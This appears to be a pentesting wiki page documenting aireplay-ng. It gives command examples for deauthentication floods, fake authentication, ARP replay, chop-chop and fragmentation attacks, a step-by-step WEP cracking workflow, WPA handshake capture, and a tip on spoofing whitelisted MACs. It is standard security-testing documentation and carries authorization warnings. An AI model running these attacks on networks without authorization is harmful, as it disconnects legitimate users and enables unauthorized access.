# Aireplay-ng

Part of the [WEP Cracking Techniques](Readme.md) module. Aireplay-ng is the packet-injection and traffic-generation tool of the Aircrack-ng suite, used to accelerate WEP cracking and to force WPA/WPA2 handshakes by injecting crafted 802.11 frames.

## Overview

Aireplay-ng generates or replays wireless traffic so that a network produces the data an attacker needs. In WEP attacks it manufactures Initialization Vectors (IVs) far faster than a passive capture, cutting cracking time from days to minutes. In WPA/WPA2 attacks it deauthenticates clients so their four-way handshake can be captured for offline cracking.

- Requires an adapter that supports **monitor mode and packet injection**.
- Almost always paired with [airodump-ng](../Wireless-Reconnaissance-and-Traffic-Analysis/Airodump-ng.md) (to capture) and [aircrack-ng](Aircrack-ng.md) (to crack).
- The target interface must be in monitor mode (e.g. `wlan0mon`) and locked to the target channel.

---

## Installation

Aireplay-ng ships as part of the aircrack-ng package.

```bash
sudo apt update
sudo apt install aircrack-ng
```

Verify the binary:

```bash
aireplay-ng --help
```

---

## Syntax

```bash
aireplay-ng <attack-mode> [options] <interface>
```

Enable monitor mode first and confirm the channel:

```bash
sudo airmon-ng start wlan0
```

---

## Parameters

### Attack modes

| Mode | Long option | Description |
|---|---|---|
| `-0` | `--deauth` | Deauthenticate one or all clients from the AP |
| `-1` | `--fakeauth` | Fake authentication + association with the AP (WEP) |
| `-2` | `--interactive` | Interactive frame selection and packet replay |
| `-3` | `--arpreplay` | ARP-request replay to mass-generate IVs (WEP) |
| `-4` | `--chopchop` | Chop-chop attack to decrypt a WEP packet without the key |
| `-5` | `--fragment` | Fragmentation attack to obtain a PRGA keystream (WEP) |
| `-6` | `--caffe-latte` | Caffe-Latte attack against an isolated WEP client |
| `-7` | `--cfrag` | Client-side fragmentation (Hirte) attack |
| `-9` | `--test` | Injection and adapter capability test |

### Common options

| Option | Argument | Description |
|---|---|---|
| `-a` | `<BSSID>` | MAC address of the target Access Point |
| `-c` | `<client MAC>` | MAC address of the target/destination client |
| `-h` | `<source MAC>` | Source MAC to spoof (must match your fake-auth or a real client) |
| `-b` | `<BSSID>` | AP MAC (used by `-3` and filters) |
| `-e` | `<ESSID>` | Target network name |
| `-x` | `<pps>` | Packets per second to inject (throttle) |
| `-D` | — | Disable AP detection (skip the "no such BSSID" check) |

---

## Examples

Test whether the adapter can inject:

```bash
aireplay-ng -9 wlan0mon
```

Deauthenticate all clients on an AP (5 bursts):

```bash
aireplay-ng -0 5 -a <BSSID> wlan0mon
```

Targeted deauth of a single client:

```bash
aireplay-ng -0 5 -a <BSSID> -c <CLIENT_MAC> wlan0mon
```

Fake authentication with a WEP AP:

```bash
aireplay-ng -1 0 -a <BSSID> -h <YOUR_MAC> -e <ESSID> wlan0mon
```

ARP-request replay to flood IVs:

```bash
aireplay-ng -3 -b <BSSID> -h <YOUR_MAC> wlan0mon
```

Chop-chop attack to recover a keystream:

```bash
aireplay-ng -4 -b <BSSID> -h <YOUR_MAC> wlan0mon
```

Fragmentation attack:

```bash
aireplay-ng -5 -b <BSSID> -h <YOUR_MAC> wlan0mon
```

Caffe-Latte against a lone WEP client:

```bash
aireplay-ng -6 -b <BSSID> -h <YOUR_MAC> wlan0mon
```

Interactive packet replay:

```bash
aireplay-ng -2 -b <BSSID> -h <YOUR_MAC> wlan0mon
```

---

## Practical Usage

**WEP acceleration workflow.** WEP is broken by collecting enough unique IVs. Aireplay-ng manufactures traffic so the IV count climbs fast:

1. Put the adapter in monitor mode and lock the channel.
2. Start capturing to disk:

   ```bash
   airodump-ng --channel <CH> --bssid <BSSID> --write wep_dump wlan0mon
   ```

3. Fake-authenticate so the AP accepts your injected frames:

   ```bash
   aireplay-ng -1 0 -a <BSSID> -h <YOUR_MAC> wlan0mon
   ```

4. Launch ARP replay; the `#Data` column in airodump-ng should surge:

   ```bash
   aireplay-ng -3 -b <BSSID> -h <YOUR_MAC> wlan0mon
   ```

5. Crack once you have ~20,000–40,000 IVs:

   ```bash
   aircrack-ng wep_dump-01.cap
   ```

If no ARP traffic exists to replay, use `-4` (chop-chop) or `-5` (fragmentation) to derive a keystream, forge an ARP packet with `packetforge-ng`, then feed it back through `-2` or `-3`.

**WPA/WPA2 handshake capture.** WPA cannot be sped up this way — the goal is a single captured handshake. Deauth an associated client and watch airodump-ng for the `WPA handshake:` banner:

```bash
aireplay-ng -0 5 -a <BSSID> -c <CLIENT_MAC> wlan0mon
```

Then crack the `.cap` offline with [aircrack-ng](Aircrack-ng.md) or Hashcat.

---

## Tips

> **Tip:** Always run the `-9` injection test before an engagement — if the adapter can't inject, every WEP-acceleration and deauth step that follows will silently fail.

- Always run `-9` before an engagement; if injection fails, the rest is wasted effort.
- Lock the interface to the target channel; a hopping interface drops injected frames.
- Use `-x 50` to throttle injection when a driver or AP chokes at full speed.
- For `-3`, a targeted deauth of one client is often the quickest way to produce an ARP packet to replay.
- Keep `airodump-ng` running in another terminal so you can watch IVs and handshakes in real time.

---

## Security Considerations

> **Warning:** Packet injection and deauthentication are active, disruptive attacks that knock real users offline and are trivially logged. Run them only against networks you own or are contractually authorized to test.

- Only test networks you own or have **written authorization** to assess — packet injection and deauthentication are active, disruptive attacks.
- Deauth floods knock legitimate users offline and are easily logged by a WIDS/WIPS.
- 802.11w (Protected Management Frames) blocks `-0` deauth against compliant WPA2/WPA3 clients.
- WEP attacks are legacy; modern networks should have migrated to WPA2/WPA3.

---

## Troubleshooting

| Symptom | Likely cause / fix |
|---|---|
| `Interface doesn't support injection` | Adapter/driver lacks injection; test with `-9`, try a supported chipset |
| `No such BSSID available` | Wrong channel, or add `-D` to skip the AP check |
| `Got a deauth/disassoc packet` during fake-auth | AP uses MAC filtering; spoof `-h` to a whitelisted client MAC |
| IV count not rising during `-3` | No ARP to replay yet — deauth a client to trigger one, or use `-4`/`-5` |
| Handshake never appears | No client associated; wait for one or target a specific `-c` client |
| `fixed channel ... -1` | Channel hopping — stop other tools and set `airmon-ng start wlan0 <CH>` |

---

## References

- Aircrack-ng documentation — https://www.aircrack-ng.org/doku.php?id=aireplay-ng
- Aircrack-ng deauthentication guide — https://www.aircrack-ng.org/doku.php?id=deauthentication

---

## Related
- [Aircrack-ng](Aircrack-ng.md) — parent suite; cracks the IVs and handshakes aireplay-ng helps collect
- [Airodump-ng](../Wireless-Reconnaissance-and-Traffic-Analysis/Airodump-ng.md) — captures the frames and displays IV/handshake progress while aireplay-ng injects
- [WEP-Cracking](WEP-Cracking.md) — the full WEP attack chain that aireplay-ng accelerates
- [WPA-and-WPA2-Cracking](../WPA-WPA2-Cracking/WPA-and-WPA2-Cracking.md) — uses aireplay-ng deauth to force a handshake capture
- [Deauthentication-Attacks](../Wireless-Denial-of-Service-Attacks/Deauthentication-Attacks.md) — the `-0` mode in depth
- [Chop-Chop-Attack](../Chop-Chop-and-Packet-Replay-Attacks/Chop-Chop-Attack.md) — the `-4` keystream-recovery attack
- [Fragmentation-Attack](../Chop-Chop-and-Packet-Replay-Attacks/Fragmentation-Attack.md) — the `-5` PRGA-recovery attack
- [ARP-Request-Replay-Attack](../Chop-Chop-and-Packet-Replay-Attacks/ARP-Request-Replay-Attack.md) — the `-3` IV-flooding attack
- [Caffe-Latte-Attack](../Caffe-Latte-Attack/Caffe-Latte-Attack.md) — the `-6` client-side WEP attack
